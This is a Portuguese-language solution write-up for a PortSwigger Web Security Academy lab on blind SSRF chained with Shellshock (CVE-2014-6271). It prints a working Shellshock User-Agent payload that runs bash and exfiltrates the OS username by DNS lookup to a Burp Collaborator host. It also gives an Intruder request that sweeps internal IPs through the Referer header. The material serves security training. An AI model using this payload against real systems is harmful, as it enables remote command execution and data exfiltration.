# Lab 07 — Blind SSRF with Shellshock exploitation

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/ssrf/blind/lab-shellshock-exploitation
**Categoria:** SSRF

## Objetivo
Usar SSRF cego (via header `Referer`) para entregar um payload Shellshock a um servidor interno vulnerável e exfiltrar o usuário do SO via subdomínio DNS no Burp Collaborator.

## Vulnerabilidade
Combinação de dois vetores: (1) SSRF via `Referer` que permite alcançar servidores na rede interna, e (2) Shellshock (CVE-2014-6271) em um servidor CGI interno que processa o `User-Agent` como variável de ambiente. O payload Shellshock no `User-Agent` é executado pelo servidor interno quando o SSRF entrega a requisição.

## Passos para resolver
1. Copiar subdomínio do Burp Collaborator.
2. Interceptar `GET /product?productId=1`.
3. Configurar o `User-Agent` com o payload Shellshock.
4. Configurar o `Referer` com o IP interno a testar (usar Intruder para varrer 1–255).
5. Quando o IP correto for atingido, o DNS do Collaborator recebe `www-data.SEU-COLLABORATOR.oastify.com`.

## Payload

**Payload Shellshock no User-Agent:**
```
() { :; }; /bin/bash -c "nslookup $(whoami).SEU-COLLABORATOR.oastify.com"
```

**Configuração do Intruder:**
```http
GET /product?productId=1 HTTP/1.1
Host: TARGET.web-security-academy.net
User-Agent: () { :; }; /bin/bash -c "nslookup $(whoami).SEU-COLLABORATOR.oastify.com"
Referer: http://192.168.0.§1§:8080/
```

- Posição de ataque: último octeto do IP no `Referer` (1 a 255)
- Quando o IP correto for atingido, o DNS do Collaborator recebe: `www-data.SEU-COLLABORATOR.oastify.com`

## Por que funciona
Shellshock (CVE-2014-6271) é uma vulnerabilidade no bash onde funções exportadas como variáveis de ambiente executam código arbitrário após o corpo da função. Em servidores CGI/FastCGI, o `User-Agent` da requisição HTTP se torna a variável de ambiente `HTTP_USER_AGENT`. Quando o servidor interno vulnerável recebe a requisição via SSRF e processa o CGI, o bash executa o payload. O `nslookup $(whoami)` exfiltra o usuário atual via DNS — confirmado pelo Collaborator.
